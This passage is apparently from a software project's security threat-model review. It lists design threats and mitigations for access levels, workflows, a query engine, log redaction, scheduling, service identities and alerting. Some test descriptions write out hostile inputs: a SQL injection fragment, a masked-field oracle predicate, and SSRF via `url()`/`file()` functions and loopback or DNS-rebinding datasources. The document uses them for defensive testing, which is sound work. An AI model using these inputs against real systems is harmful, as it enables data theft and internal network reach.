Answer: three stores (audit chain, MAC'd table with triggers, anchor file outside backups) plus an optional external witness; a lower config is ignored with an alarm and degraded health; restores never overwrite level tables and a restore into a fresh site adopts the backup's stamp; a bundle's level stamp is advisory (R48-06: the operator raises the site through the normal flow before an import is accepted); no operation in the spec lowers anything (contract test); no in product break glass (`docs/SECURITY-LEVELS.md` section 5). Residual risk, stated: the host root user and a whole disk rollback (the witness detects the latter; the former cannot be prevented locally). Test: T6.

#### S-052 MEDIUM (design): raising a level locks out admins, blocks extensions people depend on, or breaks unattended jobs
Availability is a security property too: an outage pushes operators to bypass controls. Answer: dry run impact report with a lockout check (two active admins that can pass the target's step-up and four eyes), shadow mode on real traffic, scheduled raise with cancel before it takes effect, blocked extensions keep their data and return when updated, jobs pause not delete, and a recovery token that works at the current level (never lowers it).

#### S-053 MAJOR (design): an extension lies about the security level it supports
`engines.securityLevel` is self attested. Answer: it is a filter only; core enforces the level for every extension (sandbox, permission map, resource rules, floors), so a lying manifest cannot exceed what the platform allows; admission runs the scan and `conformAccess` and shows the result; at `hardened` the conformance report hash is signed into the manifest by a pinned signer and verified at install and at periodic verification; a fixture of a lying extension is in the tests (T9). Residual: at `open` an extension can be sloppy because `open` is today's behaviour.

#### S-054 MEDIUM (design): access search is an oracle and a bulk export of the permission map
Who can do what is the map an attacker wants. Answer: the search is an authorized operation (`core.access:search`, own scope for people), results filtered by what the caller may see, no signal for invisible resources, rate and cost limits, audit of every search (filters, counts, not rows), export needs `core.access:export` with step-up from `strict` and four eyes at `hardened`, caps, watermark, agent tools mark results as untrusted data (`docs/ACCESS-SEARCH.md` section 3 and 4).

#### S-055 MEDIUM (design): the decision log leaks names or behaviour and can flood the audit store
Answer: reason codes, ids (hashed for sensitive types), no content or names; denies and policy changes always logged, allows sampled by level and sent to the telemetry pipeline, not the hash chained audit store; per tenant access and retention; rate limiting of deny logging per principal so a scanner cannot fill storage; decision log access is `core.audit`.

#### S-056 MEDIUM (existing, reasoned): test and debug surfaces (`NEBULA_TEST_MODE` login, `ui.devtools`, `window.nebula.diagnostics`) are on a switch, not a level
`testmode` refuses non loopback listeners (test exists), but nothing ties these surfaces to the security level: a high level site could still expose diagnostics. Answer: control C16 removes them at `standard` and above; a test per level asserts the routes and globals are absent. Verify in X37.3b (S).

#### S-057 MEDIUM (design): the legacy extension compatibility mode of X32.2 stays on forever
Answer: C4 turns it off at `standard`; the deadline of the legacy mode is a property of the release, and the level raise report lists legacy extensions.

#### S-058 MEDIUM (design): `open` is itself the vulnerable state, and new installs could choose it
Answer: existing sites become `open` only by upgrade (behaviour preserved, shadow engine on, Home card and quarterly audit nag); new production installs start at `standard`; `open` on a new install needs an explicit flag and a permanent banner; dev and test are `open` and refused off loopback in production (existing rule).

#### S-059 MEDIUM (design): one level for the whole site hides tenant differences, per tenant levels could be lowered by a tenant admin
Answer: site level is the floor, tenant level only above it, both monotonic with the same protections; host wide controls are site only; effective level is the max.

#### S-060 MAJOR (design): policy, level or access data changed by an automated principal (job, agent, extension, service identity)
A job or an agent that can edit grants, roles or the level is an escalation path and an injection target. Answer: `core.security` is never grantable to non human principals; `core.access` write actions by an agent need approval and step-up (X32.13 taint rule); service identities cannot hold `core.access` write; policy tables are written only through the `core.access` service with the actor recorded (`via`), and the decision for these actions always checks that the session is a human one (T6 and the matrix include a service identity and an agent row).

### What was checked and holds (ADR 0005 design)

Tenant comes from the credential; the level gate only adds denies (monotone, property T4a); the cache never decides alone (plain engine is the reference and the explain path); counters change in the same transaction as the policy write; time based inputs are outside the cache; the audit store is already insert only and hash chained and is reused for level events; `Explain` is uncached so the simulator cannot disagree with reality through the cache; extension claims do not reduce enforcement; the migration oracle is also run at each level raise.

## 7e. Design review of workflows, the query engine and end to end trace and redaction (ADR 0006, 0007, 0008; X41.1, X42.1, X43.1, 2026-12-28)

Method: design review of `docs/adr/0006-workflow-engine.md`, `docs/WORKFLOWS.md`, `docs/adr/0007-query-engine.md`, `docs/QUERY-ENGINE.md`, `docs/adr/0008-e2e-trace-and-redaction.md`, `docs/OBSERVABILITY-E2E.md` against the STRIDE checklist of section 3 and the code read for the designs (`core/server/datasource` choke point, `core/server/query`, `core/server/connector/netguard`, `core/server/wasmhost` limits, `core/server/agent/egress.go`, `core/server/journey/redact.go`, `core/server/httpapi/requestid.go`, `core/server/authz`). Severity per `docs/SECURITY-POLICY.md` section 2. All entries are threats of designs, none is an existing weakness; each has a mitigation in the design and a test that the first implementing task must include (the task list is in `docs/BACKLOG.md`, X41 to X43). No blocker. The workflow service, the query engine shell and the redaction library are not implemented until the MAJOR items have their tests written (the harness first rule of ADR 0005).

New assets and boundaries (the template of section 2, abbreviated): A1 service identity credentials and run credentials; A2 tenant data read and written by runs; A3 the control plane (availability); A4 logs, traces and audit (confidentiality of what they contain). Boundaries: TB1 control plane to worker (new, RPC with run credential), TB2 worker to remote executor network (operator configured), TB3 engine shell to planner extension (new, `SourceAccess` handles only), TB4 application to any log, trace or telemetry sink (redaction boundary). Attackers: hostile or careless workflow author (any role that may edit), hostile tenant admin, hostile data (a log line, a parameter value, a datasource response), hostile extension or planner, a person with a stolen API token.

#### S-062 MAJOR (design): workflow privilege escalation through service identities
A person who can edit a workflow but holds fewer rights than the service identity it runs as could gain the identity's rights by editing steps (add a `write` to a sensitive dataset), by binding to an identity they were not delegated, or by swapping steps after an approver bound the identity. A schedule or an MCP trigger makes this a persistent escalation.
Mitigation: binding needs `serviceidentity:use:<id>`, step-up (C7), audit, and a sha256 of the identity relevant parts of the definition; any change invalidates the binding until re-approved; the effective scope is the intersection of identity scope, step kinds' needs, `run.as.scopes` and the binder's delegation rights; `hardened` requires four eyes with a different approver; a service identity cannot start a run as another identity without `use`; schedules never borrow a login (WF015; a creator delegation is an authority record, see Amendment 2); identity disabled or binder's grant removed pauses schedules and cancels runs (ADR 0006 section 4).
Test: editor without `use` cannot save a definition with `run.as.kind = service` (403 and audit); editing a step of a bound workflow clears the binding and the next scheduled run is refused with a plain message; viewer scoped binder cannot bind an admin scoped identity; same approver as author refused at `strict`; revoke identity mid run, the next step is denied within one heartbeat.

**Amendment 2 (pass 54, R54-01, R54-03 to R54-05):** (a) the delegation is an authority record, never a session, cookie or token copy; the run credential is minted per run from the intersection of the creator's rights at approval (the ceiling) and at run time; (b) it has the lifetime and review ceilings of service identities (1 year, 90, 30, 7 days) and a last-reviewed date; (c) it is revoked or paused on session revoke, credential reset, loss of step-up capability, demotion or disable, and listed with a revoke button in the admin access view; (d) the binding hash covers `triggers` and parameter defaults and pins each `workflow.call` child by its binding hash; (e) granting `execute` on a service bound or delegated workflow needs step-up (four eyes at `hardened`), never `everyone`, never wider than the binder's rights; starting such a run uses the distinct `run` token scope or a session, with enum or typed parameters; a starter reads their own runs and outputs; (f) the control plane checks `(stepId, target)` of each `Data.Write` against the definition and the effect key includes step and target (R54-05); (g) the process executor fails closed at `standard` and above when isolation is weaker than required, workers run under a dedicated uid or user namespace and cannot read the data dir, vault key or server memory, and the effective isolation is shown in status (R54-04, S-064). Tests: promotion after approval, child edit, session revoke, expiry by level, worker writes to a target the step does not name, isolation unavailable refuses, canary file read fails. Extension step kinds: none in v1.

**Amendment 2026-12-28 (user decision):** schedules may also run as their creator through a stored delegation, and the workflow resource has a grantable `execute` action. New risks and required controls: (1) the delegation is bound to the definition hash, so editing steps invalidates it until the creator re-approves; (2) it dies when the creator is disabled, deleted or loses the rights the run needs, and the run uses rights at run time; (3) creating one needs step-up at `standard` and `strict` and four eyes at `hardened`; (4) `execute` is separate from `write`, never implied, never `everyone` by default, grant and revoke are audited and listed in the admin access view; (5) a person with only `execute` must not read steps, secrets or other people's run outputs beyond what the run record policy allows; (6) tests: edit-after-approval, creator disabled, `execute` without `write`, escalation through a sub-workflow. Review again before X41.5 code.

#### S-063 MAJOR (design): confused deputy through steps, and injection through templates
A step acts with the run identity, not the author's. A hostile parameter, a query result or an agent supplied value could steer a step to read or write something the starter did not intend: a parameter spliced into query text adds clauses; a loop variable from a data source names another datasource or dataset; a `workflow.call` runs a child with broader identity.
Mitigation: authorization on every data access by the control plane as the run identity (not the worker's claim, not the author); datasource, dataset, resource and workflow ids are literals in the definition (the id pattern of the schema refuses `${`: expressions cannot compute them in format 1); query parameters are bound values escaped per language, never concatenated (WORKFLOWS 3.5); child workflows keep the caller's identity unless the child is bound to a service identity the caller can `use`; agent started runs need approval (ADR 0006 section 12); the taint rule applies to agent sessions.
Test: a parameter value containing `" } or 1=1 --`, newlines and label braces never changes the query structure for PromQL, PPL and SQL (golden native query comparison); an id position with an expression fails validation; run as user after the starter loses the role is denied at the next step; child with a service binding without `use` refused; tainted agent session cannot start a writing workflow without a fresh approval.

#### S-064 MAJOR (design): sandbox escape or control plane compromise from a worker
A worker (process, remote or container) is the place steps run. A bug in step code, an extension step kind or the expression evaluator could give code execution in the worker; from there the attacker tries the control plane, other tenants' runs or the host.
Mitigation: workers are credential-less and stateless (no vault, no database, no listener), receive an immutable envelope and a run bound credential, and reach data only through the RPC where each call is authorized and counted; process class uses rlimits, a new session, closed descriptors, no network except the RPC socket, namespaces and seccomp where available, a private temp directory removed after the run, a death pipe so workers die with the server; the RPC rejects stale attempts, replayed `seq`, foreign run ids and oversize frames and kills a worker after repeated violations; `inproc` is limited to built in step kinds and refused at `hardened`; extension step kinds run in the WASM host with its memory and time limits; remote executors authenticate with mutual TLS to an operator named endpoint, and the run credential is bound to the executor instance (ADR 0006 sections 7 and 8).
Test: chaos cases C1 to C9 of WORKFLOWS 8.1; RPC fuzz (C7); a worker tries to read another run's id, the vault path, the database file and an outbound connection and each fails (process class); run credential used from another executor instance or after the run ended is refused; static test that `workflow/executor` does not import `vault` or the database packages.

#### S-065 MAJOR (design): resource exhaustion by runs (loops, memory, output, queue)
Loops, parallel fan out, huge outputs, many runs, retries and slow data sources can exhaust the server, a datasource or the budget, or starve other tenants.
Mitigation: hard limits enforced outside the worker (wall clock per attempt and run, memory, CPU, output bytes and rows, queries, retries, concurrency, loop iterations at most 1000, nesting 6, 300 steps); the control plane counts rows and bytes on the RPC; credit based result streaming with a kill on violation; per tenant, identity and definition quotas and queue depth; per tenant concurrency pools in the query engine; cost estimate on dry run and a budget check for scheduled runs; schedule interval at least 60 s and bounded catch up (WORKFLOWS 3.4, 3.8, 9.3).
Test: chaos cases C3, C4, C6, C10, C11, C12; a loop over 10 000 elements fails with `limit_exceeded` and no truncation; a tenant at quota cannot slow another tenant's runs (latency probe); the server stays within 250 ms p99 on a probe during the suite.

#### S-066 MAJOR (design): SSRF and internal reach through query steps and the engine
A query step or a federated request could be turned into a request to an internal service: a datasource id whose endpoint points inside, a URL in query text (`url()` table functions, file functions), redirects, DNS rebinding, or a planner extension with network access.
Mitigation: requests and definitions carry datasource ids, never URLs or hosts (WF019); endpoints are datasource configuration validated at save and checked again at dial time on the resolved address through the network guard (`connector/netguard`: private, loopback and link local ranges refused unless a narrow operator allowed range, no cross host redirects, size and time bounds); language bindings refuse SQL table functions that reach the network or file system; planner extensions have no network and use `SourceAccess` only; remote executors get no datasource endpoints (data goes through the control plane); outbound trace context only when a datasource opts in (QUERY-ENGINE 10).
Test: datasource configured with loopback, link local and a hostname that resolves to loopback is refused at save and at use (rebinding fake resolver); redirect to an internal host refused; SQL with `url(...)` and `file(...)` refused with `query_invalid`; a planner conformance run with a network canary shows no outbound connection; the existing netguard tests stay green and run against the engine path.

#### S-067 MAJOR (design): data exfiltration through write steps, outputs and actions
A run can read data the identity may read and write it where another audience can read it: a dataset shared with everyone, an index in another datasource, a report sent to an external address, a notification channel (egress sink), a step output served through the run API.
Mitigation: `write` needs `write` on the target resource, checked per call; a new dataset starts owner only (ADR 0004 default); writes to a datasource are limited to targets the datasource's own permission allows, and restricted fields (field mask) are removed or masked before the write (the engine applies restrictions to the frames a run holds; a write never re-widens them); notification and report actions go through X34 and X35.6 rules (allow listed recipients, external approval, redaction, audit with hash); run outputs are read with `read` on the workflow and filtered again by the field restrictions of the reader; `mode: replace` needs a confirmation flag in the UI and an audit row with row counts; quotas on rows written; effect records with payload hash; audit of every write with target and counts.
Test: a run as identity A copies a restricted field into a shared dataset: the field is masked in the stored data and the audit row says so; a viewer of the run cannot read rows their datasource permission hides; external recipient without approval refused; `replace` without the confirmation is a validation error; rows written over quota fail the run and leave a consistent effect record.

#### S-068 MAJOR (design): the query engine becomes a bypass of access control, or leaks across tenants through cache and federation
A replaceable planner could skip authorization; federation could join across a masked key or tenants; a result cache could serve rows computed for a broader principal; aggregates over denied fields leak through counts.
Mitigation: the enforcement shell is core and not replaceable; planners receive only `SourceAccess` handles that authorize, restrict, limit and audit each call; restrictions are typed, pushed down where a connector declares it, verified on every result frame, otherwise engine side only when exact, else `restriction_unsupported`; joins on masked keys and aggregates over denied fields refused (lineage); the cache key contains tenant and restriction fingerprint and the epoch vector, authorization is evaluated before every lookup; no cross tenant source can be named; contributed planners are conformance gated and disabled with an alarm on a violation (QUERY-ENGINE 2, 6, 7).
Test: conformance kit sections 2, 3, 5 and 7 of QUERY-ENGINE 8.2 on the reference planner and on a deliberately malicious test planner that tries to call a connector directly, read a secret, query another tenant's datasource id and return extra fields (all fail); adversarial query corpus for restrictions (aliases, subqueries, unions, `SELECT *`, aggregates); two principals with different masks never share a cache entry; every epoch bump produces a miss.

#### S-069 MAJOR (design): redaction bypass
PII or secrets reach a log, trace, audit row, journey or model payload because a sink was not wrapped, a rule misses an encoding, a field is named unexpectedly, the allow list is too wide, a tenant weakens rules, an error path logs raw input, or the redaction call fails open or is slow enough to be switched off under load.
Mitigation: one library, sinks accept values only through it (wrapper types, a static scan rule banning direct writers, a completeness test over all registered sinks); floor rules not configurable and not allow-listable; unregistered fields dropped for registered sinks; fail closed on error, timeout or oversize; tenants may only tighten; rules and allow changes audited; per call budget and input cap so a hostile input cannot make redaction a denial of service; the canary corpus sweep across all sinks with variants (encodings, splits, homoglyphs, nested JSON, multi line, headers, stack traces, connector errors) plus a mutation run that proves the sweep fails when a rule is removed (OE 5 and 10).
Test: OE 10.2 items 1 to 4 and 8; allow entry for a credential class is rejected at load; a tenant rule that removes a shipped rule is rejected; panic inside `Apply` yields a drop and a counter; crash and panic output contain no canary.

#### S-070 MEDIUM (design): log injection, forged correlation and trace headers
Newlines, ANSI, bidi and zero width characters in user values forge or hide log lines; a hostile `traceparent` or correlation header pollutes traces, collides with another user's ids to read their trace, or forces full sampling; user text as a span name or metric label explodes cardinality.
Mitigation: structured JSON events, user text only as values, escaped and capped; keys, span names and metric labels from templates and registries; strict parsing of incoming ids, replaced when invalid, never echoed raw, never used for authorization or sampling; trace read access is by tenant and permission, not by knowing an id; viewers render text only (OE 3 and 7).
Test: OE 10.2 items 6 and 7; a request carrying another tenant's trace id does not expose that trace to the caller; sampling flag in the header ignored.

#### S-071 MAJOR (design): debug mode left on or reachable in production
Dev debug keeps full bodies, parameters and outputs. If it can be enabled in a hosted deployment, by a flag, an env var, a proxy header or a tenant admin, every request becomes a data store of secrets and personal data.
Mitigation: eligibility is a conjunction (dev or test mode, loopback listeners, level `open`, no OIDC, no proxy evidence) checked at start and at each capture; standard level removes the routes and code from production builds; a hosted deployment has no switch; memory only ring, never exported, banner and response header; the credential floor of redaction stays on in debug; runtime detection of forwarded headers turns capture off and raises an alarm; the diagnostic capture in production is a different, redacted, time boxed, audited feature with a level ladder (OE 4).
Test: OE 10.2 item 5; a production build contains no route of the capture viewer (build test); raising the level to `standard` turns capture off at once; a test that sets every config key and env var named `debug`, `trace` or `capture` in production configuration cannot enable bodies.

#### S-072 MEDIUM (design): the trace and log store becomes a bulk data and metadata leak
Even redacted, traces show who did what, when, to which datasource; a self observability datasource would let any user with datasource access read other tenants' operations or an admin read personal behavior.
Mitigation: tenant id on every span and event, per tenant row restriction on the self observability datasource, platform logs operator only, `core.diagnostics` authorization type with audited reads, export as step-up, retention ceilings by level, no query text or parameters in traces (OE 8).
Test: cross tenant read of spans and logs denied through API, MCP and the query engine; export without step-up refused; retention janitor removes expired data; audit row written for an admin read of person-identifying spans.

#### S-073 MEDIUM (design): a rogue or compromised remote executor, or a stolen run credential
A remote or container executor is operated outside the core trust zone; it could replay an old run, claim another run's work, or exfiltrate the data it is sent.
Mitigation: mutual TLS to an operator named endpoint pinned in configuration; run credential bound to run, attempt and executor instance, short lived, revoked at the end; envelope contains no secrets; data volume per run capped by the control plane; remote classes can be forced or forbidden by tenant policy and level; results validated against caps and types; at-least-once with idempotent writes tolerates replays.
Test: credential replay after run end or from another instance refused; executor returning a result for a different attempt is ignored; an executor class not allowed for the tenant cannot be selected by a definition; envelope scan test for secret-shaped content.

#### S-074 MEDIUM (design): migration regression, a path that bypasses the engine, or a weaker shadow mode
During the staged migration of extension backends a caller could keep using the old path (so restrictions and cache epochs are inconsistent), or `legacy` and `engine` modes could differ in authorization.
Mitigation: `legacy | shadow | engine` mode per site, the facade is the same shell steps, shadow compares and logs diffs (hashes and shapes only, never rows; same principal and restriction; bounded load, it doubles query load) but never returns the engine answer, deny by default route coverage as a ratchet (a new route calling `datasource.Service.Query` directly fails the test after M1), conformance equivalence per entry point, removal of legacy after two clean releases (QUERY-ENGINE 8).
Test: equivalence and shadow diff tests (QUERY-ENGINE 8.2 item 1 and 2), repository test that only the engine package imports the connector registry's `Query` path after M1, restriction tests run in both modes until legacy is removed.

#### S-075 MINOR (design): deterministic tokenization is an oracle and a new personal identifier
Stable tokens of emails or IPs let anyone with the key (or the ability to submit chosen values and read the token) confirm guesses; tokens persist across logs and become personal data themselves.
Mitigation: keyed HMAC with a per tenant vault key, off by default, never used for secrets, rotation, tokens treated as personal data for retention and access, tenant can disable, no API that returns a token for a submitted value to non admins (OE 5.3).
Test: tokens differ across tenants and after rotation; no endpoint tokenizes caller supplied values for non admins; deleting the tenant key makes old tokens unlinkable to new ones.

#### S-076 MAJOR (design): masked and restricted fields leak through predicates, sorting and grouping (pass 54, R54-06)
The query engine refused join keys and aggregates over masked fields and masked the output, but a caller who may filter, sort or group on a masked field reads it by search (`WHERE ssn LIKE '1%'`, binary search on row presence, `ORDER BY field LIMIT 1`, `GROUP BY`, top-k).
Mitigation: field lineage covers every position; a restricted or masked field in any non projection position (predicate, having, join condition, sort, group, distinct, window, top-k, compute input) is refused with `restriction_unsupported`; languages without a parser that can prove positions refuse restricted sources; counts, ordering and totals are computed after row filters (QUERY-ENGINE 6.4).
Test: the oracle cases listed in QUERY-ENGINE 8.2 item 3 are refused on every connector and entry point, in `legacy`, `shadow` and `engine` modes.

#### S-077 MEDIUM (design): dev debug capture eligibility is a header heuristic (pass 54, R54-07)
Debug capture keeps full bodies. Loopback and forwarded header checks pass behind a local reverse proxy (the topology of the test site), which presents remote clients as loopback and need not add headers.
Mitigation: positive operator proof: an explicit local-only flag plus a per-process random viewer token in a 0600 file that the viewer must present; non loopback peers always refused; `Via`, `Forwarded`, `X-Forwarded-*`, `X-Real-IP`, `CF-*` and a non loopback `Host` are violations; off by default at existing `open` sites; R49-03b (`server.dev` and `testmode.enabled` on a non loopback listener) closes first (OBSERVABILITY-E2E 4.1).
Test: capture refused behind a loopback proxy without the token; token absent or wrong refused from loopback; each header violation turns capture off with audit and alarm.

### What was checked and holds (designs of section 7e)

Tenant comes from the credential everywhere (runs, queries, cache keys, spans); the workflow definition carries no credential and no endpoint; workers hold nothing durable; the existing choke point (`datasource.Service.Query`) already enforces scope, allowlist, row cap, timeout, cost guard and audit, so the engine adds enforcement rather than relocating it; denials are audited and not sampled; the connector interface is unchanged, so no connector can be broken by the first migration step; journeys and agent egress keep their behavior at the move into the shared redaction library (golden tests).

## 7f. Design review of the scheduler, service identities and reporting (ADR 0009, X35.1, 2026-12-28)

Method: design review of `docs/adr/0009-scheduler-and-service-identities.md`, `docs/SCHEDULER.md`, `docs/SERVICE-IDENTITIES.md`, `docs/REPORTING.md` against the STRIDE checklist of section 3, the requirements R47-02 and R47-08 of section 7c, and the code of `core/server/workflow` (delegations, `Options.StepUp`, `Principals`, `Identities`), `core/server/auth` (tokens, scopes, `CurrentPrincipal`) and `core/server/authz`. Nothing is built. Each finding has its mitigation in the named section and a test id. No blocker; the order of work (identities before the first unattended run) is itself a mitigation of S-078 and S-079.

| # | Sev | Threat | Mitigation (where) | Test |
|---|---|---|---|---|
| S-078 | major | Confused deputy: a low rights person binds a job to a stronger identity, or edits a bound job to widen it | `use` grant, step-up (four eyes at hardened), effective scope is identity, kind need, binder ceiling (and author rights for reports); job hash change pauses it (SERVICE-IDENTITIES 4, 5, 6) | SCH-S2, SID-1, SID-4 |
| S-079 | major | Stale authority: creator or binder removed, demoted or credentials reset; identity revoked; older version runs under a newer approval | live checks at trigger and every step, pause pending review, exact version hash (R64-01), cancel within heartbeat (SCHEDULER 9) | SCH-S3 |
| S-080 | major | Forged or replayed trigger; leaked trigger key runs jobs at chosen times | signed envelope, expiry 300 s, run key unique, `at` must be a real occurrence in the window, tenant from the key, replay returns the existing run, key rotation and revoke (SCHEDULER 5) | SCH-S1, `FuzzTriggerEnvelope` |
| S-081 | medium | A provider (cloud account compromise) runs jobs the tenant did not define, or holds the service credential | provider gets ids and schedules only, no params, no identity; core derives occurrences; switch protocol revokes old key (SCHEDULER 4, 4.1) | SCH-S6 |
| S-082 | medium | Schedule flooding and cron bombs exhaust workers or the datasource, or starve other tenants | five field cron, interval floors, jobs and concurrency caps per tenant, per identity run budget, fair queue, bounded catch up (SCHEDULER 7, 11) | SCH-S7, CH-S9 |
| S-083 | major | Tenant isolation: trigger keys, queues, run rows, artifacts or identities cross tenants | tenant from key or credential only, every key and row tenant scoped, identical answers for unknown and foreign job, fair scheduling, per tenant vault key (SCHEDULER 5, 7) | SCH-S1, SCH-S4, cross tenant negatives |
| S-084 | major | Secrets in job parameters, results, errors, history and logs | parameters strict schema, secret fields refused, `secretRef` only, `scheduler.run` and `report` redaction profiles, canary sweep (SCHEDULER 6) | SCH-S5, RPT-5 |
| S-085 | major | Service credential used as a login, at the extension bridge, to mint tokens, or through the agent | no session creation, route allowlist `x-nebula-service` default closed, bridge refuses, reserved names, never an approver, secret returning operations not MCP exposed (SERVICE-IDENTITIES 3, 7, 11) | SID-3, SID-6 |
| S-086 | major | Report exfiltration: recipient chosen by data or by an attacker, external mail, link guessing, CSV formula injection, attachments leave our controls | allowlist, external approval with expiry, link default with live `read` check, no data derived recipients, formula neutralization, caps, delivery effect record (REPORTING 3, 4) | RPT-2, RPT-3 |
| S-087 | medium | Pausing jobs or alert evaluation hides incidents; an agent pauses; a dead scheduler silences its own alarm | RBAC, reason, `until` limit by level (C22), audit, Home shows paused, agent pause needs approval and falls under R43-03; the dead man's switch is the core sweeper with direct notification and a `/healthz` lag field, not a scheduler job (SCHEDULER 8, 12) | SCH-S4, CH-S6 variant (provider dead, health alert fires) |
| S-088 | medium | Clock manipulation, skew, DST: double or lost runs, runs replayed after a clock step | occurrences in UTC, run key uniqueness, bounded catch up, skew allowance 60 s (SCHEDULER 7) | SCH-U1, CH-S3 to S5 |
| S-089 | medium | Provider switch or toggle causes double runs, lost jobs or an unauthorised swap | step-up and audit on `scheduler.provider`, `switching` state, full `Sync`, unique run keys (SCHEDULER 4.1) | CH-S6, CH-S7 |
| S-090 | medium | Time of check to time of use between approval and run (job edited, identity widened, workflow version swapped) | hash of exact version, ceiling recorded at approval, live identity state, child workflow pins (SERVICE-IDENTITIES 6) | SCH-S3, SID-4 |
| S-091 | medium | Service credential leaked through logs, audit, idempotency cache, UI, support export | shown once, only a hash stored (`kid | claims | secret`), `x-nebula-secret-response`, canary sweep; failures limited by source address (trusted proxy resolution, IPv6 /64) and `kid`, never locked by anonymous input, delay only on failing requests; use tracking and review prompt (SERVICE-IDENTITIES 3, 8) | SID-2 |
| S-092 | major (when built) | PNG and PDF renderer: SSRF, local file read, credential theft, sandbox escape | not offered until separately reviewed; requirements REPORTING 8 (process isolation, token less, no network, one time data feed) | RPT-8 |

Pass 72 additions (R72-03 to R72-16, written into the documents; the four majors before X35.2 starts):

| # | Sev | Threat | Mitigation (where) | Test |
|---|---|---|---|---|
| S-093 | major | The anonymous trigger endpoint is starved by garbage carrying the real `kid` (per key limit counted before the signature), the real provider is throttled by constant limits, and replays flood the insert only audit chain | address limit counts failed verifications only (trusted proxy address, IPv6 /64), provider ranges exempt from the penalty, per key limit derived from the tenant's jobs and interval floor, count a key only after the signature verified, aggregated audit rows (SCHEDULER 5; R73-01, R73-06) | SCH-S1 (10,000 bad signature requests with the real kid), SCH-S7 (200 valid triggers a minute from one address are all accepted) |
| S-094 | major | `workflow.run` jobs run someone else's authority unattended (creator picks a service bound workflow or parameters without `execute`) | `execute` on the target at create, approval and live at each trigger, parameters validated, workflow hash and pinned children in the job hash (SCHEDULER 12) | SCH-S2, SCH-S10 |
| S-095 | major | The author's rights cap content only for reports: alert annotations and export artifacts hand data to people who cannot query it | `contentCap` per kind (default author), closed alert text template, export download rule (SCHEDULER 6, 12) | SCH-S9, RPT-1 variants |
| S-096 | major | The report source ("latest") is outside the binding hash: editing a saved query or dashboard changes what runs under approved authority | source content hash in the binding hash, "latest" waits for re-approval (REPORTING 2, SERVICE-IDENTITIES 6) | RPT-1 |
| S-097 | medium | The dead man's switch runs on the scheduler it watches | core sweeper plus direct notification and `/healthz` lag (SCHEDULER 12) | CH-S6 variant |
| S-098 | medium | An empty datasource intersection returned as a nil slice means unrestricted | never nil, typed set, mint refuses nil (SERVICE-IDENTITIES 2) | SID-1 property and negative test |
| S-099 | medium | Credential lockout counted by the identity named in the public claims lets anyone lock a CI out; MAC and stored hash scheme inconsistent | stored hash scheme, failures by source address and kid, lock only after a correct secret is refused (SERVICE-IDENTITIES 3, 8) | SID-2 |
| S-100 | medium | A manual run claims the run key of an occurrence and suppresses it; parameter overrides and mail abuse through `execute` | disjoint key classes, stored version and parameters only, rate limits (SCHEDULER 3, 8) | SCH-S8 |
| S-101 | medium | A demoted binder does not narrow the job (ceiling only) | live subset check at every trigger (SERVICE-IDENTITIES 5, 6) | SCH-S3 variant |
| S-102 | medium | `Sync` amplification and a compromised provider hides incidents by answering `unsupported` | coalescing, jitter, provider caused pauses are incidents (SCHEDULER 4) | SCH-S11, CH-S6 |
| S-103 | minor | Unbounded schedule arithmetic; one audit row per run floods the chain and a strict audit failure stops evaluation | 5 year horizon, O(K) missed computation, summary audit rows, defined C9 behavior (SCHEDULER 7, 10) | SCH-U1, CH-S3, load test |
| S-104 | minor | `secretRef` without rules; agent tools that appear to bind; CSV header formulas; non empty recipient defaults; report names as phishing text | no secretRef in v1, agent tools propose only, header guard, empty defaults, plain length limited names (SCHEDULER 6, SERVICE-IDENTITIES 11, REPORTING 2, 3, 4) | SID-3, RPT-3, RPT-9 |

### What was checked and holds (designs of section 7f)

Tenant comes from the credential or the trigger key; no run executes without a live authority check and an engine decision as the run principal; the workflow engine already refuses stale delegations by exact version hash and re-reads the person before each step, and the same hooks serve identities; the audit store is insert only and hash chained; secrets are write only in the vault; delivery uses the egress rules of S-024; level controls only tighten.

## 7g. Design review of alerting, anomaly detection and notifications (ADR 0010, X34.1, 2026-12-28)

Method: design review of `docs/adr/0010-alerting-and-notifications.md`, `docs/ALERTING.md` and `docs/NOTIFICATIONS.md` against the STRIDE checklist of section 3, the requirements R47-08 and section 7c, the S-024 egress rules, and ADR 0009 (S-078 to S-104, which alerting inherits for evaluation). Nothing is built. Each finding has its mitigation in the named section and a test id. No blocker; the order of work (scheduler core and service identities before the first rule evaluates, the notify core with its egress tests before the first channel) is itself a mitigation of S-105 and S-106.

| # | Sev | Threat | Mitigation (where) | Test |
|---|---|---|---|---|
| S-105 | major | A rule author exfiltrates data or spams people by choosing recipients, hosts or free text in a rule | rules carry no recipient, channel or URL; routing is an admin owned policy; labels only from a registry; closed templates; default receiver is banner only; content capped by the author's live rights (ALERTING 2, 7, NOTIFICATIONS 6, 7) | ALR-S1, NTF-S4 |
| S-106 | major | Webhook and SMTP targets are SSRF: private ranges, DNS rebinding, redirects, response bodies as an oracle, IP literal forms | exact named host, resolve then pin the checked address, netguard, no redirects, port allowlist, TLS required, response discarded beyond a status class, test notification fixed (NOTIFICATIONS 8, 13) | NTF-S1, NTF-S10 |
| S-107 | major | Channel secrets (including webhook URLs that carry a token) leak through config, exports, logs, errors, delivery records, the extension or the browser | vault slots written once and never read back (`none`), injection by host, error codes not raw text, rotation audited, secret canary sweep (NOTIFICATIONS 4, 8) | NTF-S2, ALR-S8 |
| S-108 | major | Markup, mention, header and template injection in email and chat from data (labels, names, series text) | closed template, no logic, per profile escaping after redaction, subject CRLF refused, mentions neutralized, links built by core only, injection fixtures in the conformance kit (NOTIFICATIONS 6) | NTF-U, NTF-S3 |
| S-109 | major | Silences and pauses hide incidents: indefinite or broad silences, silencing the system alarm, an agent or attacker silencing | reason, `endsAt` maximum by level (C23), matchers within the silencer's `write` set, broad silences need admin with step-up, system class not silenceable by rules, banner and expiry digest, agent write tools need approval and the taint rule (ALERTING 6) | ALR-S4 |
| S-110 | medium | Notification storms and email bombs: floods a channel or provider, exhausts the queue, hides the real alert, burns another tenant's share | per tenant, channel and recipient limits, grouping and digest, circuit breaker, fair dispatch, bounded queue, one storm incident (NOTIFICATIONS 11, ALERTING 7) | NTF-S6, CH-N |
| S-111 | major | Evaluation confused deputy: a viewer's rule runs with the identity's wider rights; a removed author's rule keeps reading data; a tuning edit widens a query | ADR 0009 binding, author live rights as content cap, hash over datasource, query, identity and interval, `denied` and `pending_review`, old approved version keeps evaluating (ALERTING 3.2) | ALR-S2, ALR-S3, SCH-S9 |
